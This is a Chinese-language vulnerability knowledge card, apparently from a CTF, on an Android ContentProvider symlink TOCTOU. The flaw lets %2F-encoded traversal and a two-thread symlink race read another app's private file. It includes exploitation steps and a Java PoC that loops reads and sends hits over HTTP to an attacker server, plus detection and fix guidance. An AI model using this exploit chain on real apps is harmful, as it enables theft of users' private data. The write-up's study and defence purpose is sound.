---
id: mobile-android-contentprovider-openfile-symlink-toctou-canonical-bypass
title: Android ContentProvider openFile 符号链接 TOCTOU：canonical 校验通过后 ParcelFileDescriptor.open 按未规范化路径打开，%2F 绕过 getLastPathSegment 读私有文件
type: scenario
domain: mobile
path: mobile/android
technique: android-contentprovider-openfile-symlink-race-canonical-check-toctou
aliases:
- ContentProvider 符号链接竞态
- canonical 校验绕过
- getCanonicalPath TOCTOU
- getLastPathSegment %2F 绕过
- ParcelFileDescriptor.open 符号链接
- Android CTF Gold Droid
- symlink 竞争读私有文件
tags:
- android
- content-provider
- toctou
- symlink
- path-traversal
- canonical-path
- file-read
- data-disclosure
- mobile
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V775
  verified_at: '2026-11-14T17:45:32+08:00'
  notes: 已对照原文及全部23图核对：openFile 先 canonical 前缀校验再 ParcelFileDescriptor.open(file)（内部用 file.getPath() 未规范化 Os.open）、%2F 绕过 getLastPathSegment、双线程 ln -sf 在 sandbox/file1 与 /data/data/<victim>/files/flag 间切换、需 adb shell setenforce 0，均与原文代码及图18-21一致；图22/23 logcat/HTTP 日志见实际读到 flag 内容。与 mobile-android-content-provider-path-traversal-file-read-db-download 为相关但不同链（无校验静态 ../ vs 有 canonical 校验的 symlink TOCTOU），保留。未验证点：竞态命中率依赖设备时序，未独立复现；原文未标注受影响版本。
---

## 一句话结论

Android ContentProvider 的 `openFile` 即使做了 `file.getCanonicalPath().startsWith(baseDir)` 的目录穿越校验，只要随后调用 `ParcelFileDescriptor.open(file)`——它内部用未规范化的 `file.getPath()` 直接 `Os.open()`——校验与打开之间就存在符号链接 TOCTOU：攻击者用 `%2F` 编码的 URI 段让 `uri.getLastPathSegment()` 解码出含 `../` 的路径（绕过按段拼接的限制），把目标指向自己可控的 symlink，再用两个线程以毫秒级频率把 symlink 在「合法文件」与「受害者私有 flag」之间来回切换，使校验时 canonical 落在合法目录、打开时 symlink 已指向私有文件，从而跨应用读取受害者的私有文件。该竞态依赖 SELinux permissive（`adb shell setenforce 0`），真实设备默认 enforcing 时跨应用私有目录访问会被拒绝。

## 原理

- **openFile 的校验与使用分离**：漏洞 Provider 的 `openFile(uri, mode)` 先 `File file = new File(getExternalFilesDir("sandbox"), uri.getLastPathSegment())`，再检查 `file.getCanonicalPath().startsWith(file0.getCanonicalPath())`（`file0` 为 external sandbox 目录），不满足即 `throw IllegalArgumentException`；通过后调用 `ParcelFileDescriptor.open(file, MODE_READ_ONLY)`。
- **`getCanonicalPath` 与 `ParcelFileDescriptor.open` 对 symlink 的处理不一致**：`getCanonicalPath()` 会解析路径中的符号链接（与 `getAbsolutePath` 不同：链接文件返回实际目标路径）。而 `ParcelFileDescriptor.open` 调用的 `openInternal(file, mode)` 只取 `file.getPath()` 交给 `Os.open(path, ...)`——不解析链接、直接用当前路径字符串打开。若检查时 symlink 指向 sandbox/file1（canonical 在 sandbox 内，检查通过），open 时 symlink 已被切到受害者的 `/data/data/<victim>/files/flag`，内核按 open 时刻的链接目标打开私有文件。
- **`%2F` 绕过 `getLastPathSegment()` 的分段**：Provider 通常会认为 `uri.getLastPathSegment()` 只是单个文件名，但 `Uri` 的 path segment 在编码后不按 `%2F` 切分，`getLastPathSegment()` 返回前会进行 URL 解码，`..%2F..%2F...%2Fdata%2Fdata%2F<attackPkg>%2Fsymlink` 解码后得到含 `/` 与 `../` 的路径；`new File(base, 该字符串)` 于是从 external sandbox 逐级跳出，指向攻击者私有目录中的 symlink（攻击者对它们有写权限，可自由 `ln -sf`）。
- **为什么 symlink 放在攻击者私有目录**：检查阶段 canonical 必须落在合法 sandbox 内才不抛异常，因此通过「sandbox 内的路径穿越到攻击者私有目录的 symlink，而 symlink 当前指向 sandbox 内合法文件」让检查通过；打开阶段再让 symlink 指向受害者私有文件。攻击者私有目录下的文件/链接由攻击者进程创建（`chmod -R 777` 解决 DAC），但受害者 Provider 进程跨应用访问该目录还受 SELinux 的 app 数据隔离限制——所以必须先 `setenforce 0`，enforcing 下平台会拒绝该 open，链路不成立。
- **竞态窗口**：检查（canonical）与打开（open）之间只隔少量指令，作者用两个后台线程 `Thread.sleep(1)` 交替执行 `ln -sf 合法文件 symlink` 与 `ln -sf 私有flag symlink`，第三个线程每 10ms 调用一次 ContentResolver 读取，反复命中「检查时合法、打开时非法」的组合。
- **为什么能读到**：open 由受害者 Provider 进程（受害者 UID）执行，目标虽为攻击者私有目录中的链接，最终解析到受害者自己的私有文件，等于受害者进程主动打开了 flag；攻击者通过返回的 ParcelFileDescriptor 读到的就是 flag 内容。

## 触发条件

- 受害者 ContentProvider 已导出（无读权限或普通权限即可），其 `openFile/openInputStream` 使用 `getLastPathSegment()` 拼接路径；存在 `getCanonicalPath` 之类校验但随后用 `ParcelFileDescriptor.open(file)` / `Os.open(file.getPath())` 打开。
- 目标 Android 环境 SELinux 为 permissive（CTF/模拟器可 `adb shell setenforce 0`；真实设备默认 enforcing 时不成立）。
- 攻击者可安装恶意 App、能在自身私有目录创建/切换符号链接（`ln -sf` 或 Os.symlink），并具备执行 Runtime.exec 的权限。
- 攻击者对受害者 ContentProvider 的 authority 与 URI 映射已知。

## 利用步骤

1. 反编译受害者 APK，定位 VulProvider：确认 `openFile` 的拼接逻辑（`getLastPathSegment` + `getCanonicalPath` 校验 + `ParcelFileDescriptor.open`），记录 authority 与 external sandbox 路径。
2. 环境准备：`adb shell setenforce 0` 关闭 SELinux；攻击者 App 对自己的 dataDir 执行 `chmod -R 777`。
3. 构造穿越 URI：`content://<authority>/` + `..%2F..%2F...%2Fdata%2Fdata%2F<attackPkg>%2Fsymlink`，使 `getLastPathSegment()` 解码后为 `../../.../data/data/<attackPkg>/symlink`。
4. 创建 symlink（如 `<attackPkg dataDir>/symlink`），起两个线程交替 `ln -sf <合法文件> symlink` 与 `ln -sf /data/data/<victimPkg>/files/flag symlink`。
5. 第三个线程循环 `getContentResolver().openInputStream(uri)`，读取返回内容；命中非预期内容（flag）时经 HTTP/Socket 外传。
6. 记录结果与命中率，按授权范围清理 symlink 与恶意 App。

## PoC

```java
// 攻击者 App 关键逻辑（示意）
String root = getApplicationInfo().dataDir;          // /data/data/<attackPkg>
String symlink = root + "/symlink";
Runtime.getRuntime().exec("chmod -R 777 " + root).waitFor();

String path = "content://<victim-authority>/" +
    "..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F" +
    "data%2Fdata%2F<attackPkg>%2Fsymlink";           // getLastPathSegment 解码后带 ../

// 线程 1/2：毫秒级切换 symlink 目标（合法 <-> 受害者私有 flag）
new Thread(() -> { while (true) { Thread.sleep(1);
    Runtime.getRuntime().exec("ln -sf /sdcard/Android/data/<victimPkg>/files/sandbox/file1 " + symlink).waitFor();
}}).start();
new Thread(() -> { while (true) { Thread.sleep(1);
    Runtime.getRuntime().exec("ln -sf /data/data/<victimPkg>/files/flag " + symlink).waitFor();
}}).start();

// 线程 3：循环请求 Provider，命中即外传
new Thread(() -> { while (true) {
    Thread.sleep(10);
    String data = readUri(Uri.parse(path));          // ContentResolver.openInputStream
    if (data.length() > 0) httpGet(data);            // 经 HTTP 回传到攻击者服务器
}}).start();
```

```text
受害者 VulProvider.openFile（漏洞形态）：
  File file0 = getContext().getExternalFilesDir("sandbox");
  File file = new File(getContext().getExternalFilesDir("sandbox"), uri.getLastPathSegment());
  if (!file.getCanonicalPath().startsWith(file0.getCanonicalPath()))
      throw new IllegalArgumentException();          // 检查：解析 symlink 后的真实路径
  return ParcelFileDescriptor.open(file, 0x10000000); // 使用：file.getPath() 未规范化直接 Os.open
```

前置环境：`adb shell setenforce 0`（SELinux permissive），否则跨应用访问攻击者私有目录被拒绝；本地验证时 flag 内容出现在 logcat/HTTP 日志中。

## 变体与关联

- 无竞态变体：若 Provider 直接把 URI path 拼接且完全不做 canonical 校验，可直接 `../` 穿越，见 [[mobile-android-content-provider-path-traversal-file-read-db-download]]（相同点为 ContentProvider openFile 任意文件读取；差异点为候选卡是无校验的静态 `../`，本卡是「有 canonical 校验但检查/使用分离」的符号链接 TOCTOU 竞态，且需 SELinux permissive）。
- 相关：`getCanonicalPath` 与其他「检查后使用未规范化路径」的 API（`File.exists` + `FileInputStream`、`ZipFile` 等）同样存在 symlink 竞态思路。
- 边界：SELinux enforcing 的真实设备不成立；Provider 若在 open 前再次 canonical 检查或使用 `open()` 后 `fstat` 校验 inode/路径，竞态被阻断；Android 10+ 分区存储与 scoped storage 会改变 external 路径布局。

## 检测与防御

- 检测：Provider 侧记录对含 `%2F`/`..` 的 URI 段的 openFile 请求；短时间高频 open 同一 URI 且伴随符号链接创建（需 root/调试环境）；应用私有目录出现 `ln -sf` 调用与跨应用访问。
- 修复：openFile 使用 `getCanonicalPath` 校验后，直接以 canonical 路径构造 `ParcelFileDescriptor`（`new File(canonicalPath)`），不要再用原始 `file` 打开；或使用 `Os.open` 后 `fstat`/`readlink` 复核实际目标仍位于 baseDir；拒绝含编码分隔符的 path segment。
- 加固：Provider 不导出或加 signature 权限；保持 SELinux enforcing（不要 root 后 setenforce 0）；`file_paths`/Provider 映射只开放最小目录；对 URI 做白名单校验而非仅路径前缀。
